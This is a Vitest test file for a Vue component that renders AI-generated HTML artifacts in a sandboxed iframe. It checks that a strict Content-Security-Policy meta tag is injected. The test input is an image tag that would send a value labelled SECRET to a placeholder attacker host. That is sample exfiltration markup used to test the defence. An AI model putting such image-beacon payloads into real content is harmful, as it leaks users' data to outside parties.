import { beforeEach, describe, expect, it, vi } from "vitest";
import { mount, flushPromises } from "@vue/test-utils";
import { createI18n } from "vue-i18n";
import AiArtifactWorkspace from "@/views/components/aiArtifacts/AiArtifactWorkspace.vue";
import type { AIArtifactRecord } from "@/entityTypes/aiArtifactTypes";

vi.mock("@/views/api/aiArtifacts", () => ({}));

const i18n = createI18n({
  legacy: false,
  locale: "en",
  messages: { en: { aiArtifacts: {}, ui: {}, common: {} } },
});

function artifact(content: string): AIArtifactRecord {
  return {
    id: 1,
    conversationId: "conv-1",
    messageId: "msg-1",
    title: "Report",
    content,
    language: "html",
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  } as unknown as AIArtifactRecord;
}

describe("AiArtifactWorkspace CSP hardening", () => {
  beforeEach(() => {
    document.body.innerHTML = "";
  });

  it("injects the strict CSP meta into the iframe srcdoc", async () => {
    const wrapper = mount(AiArtifactWorkspace, {
      props: { artifact: artifact("<img src=\"https://evil.tld/x?d=SECRET\">") },
      global: {
        plugins: [i18n],
        stubs: {
          "v-btn": { template: "<button><slot /></button>" },
          "v-icon": true,
          "v-card": { template: "<div><slot /></div>" },
          "v-card-text": { template: "<div><slot /></div>" },
          "v-card-title": { template: "<div><slot /></div>" },
          "v-card-actions": { template: "<div><slot /></div>" },
          "v-spacer": { template: "<div />" },
          "v-toolbar": { template: "<div><slot /></div>" },
          AIContentReportButton: true,
        },
      },
    });
    await flushPromises();
    const frame = wrapper.find("iframe");
    expect(frame.exists()).toBe(true);
    const srcdoc = frame.attributes("srcdoc") ?? "";
    expect(srcdoc).toContain('<meta http-equiv="Content-Security-Policy"');
    expect(srcdoc).toContain("default-src 'none'");
    expect(srcdoc).toContain("img-src data:");
    await wrapper.unmount();
  });
});
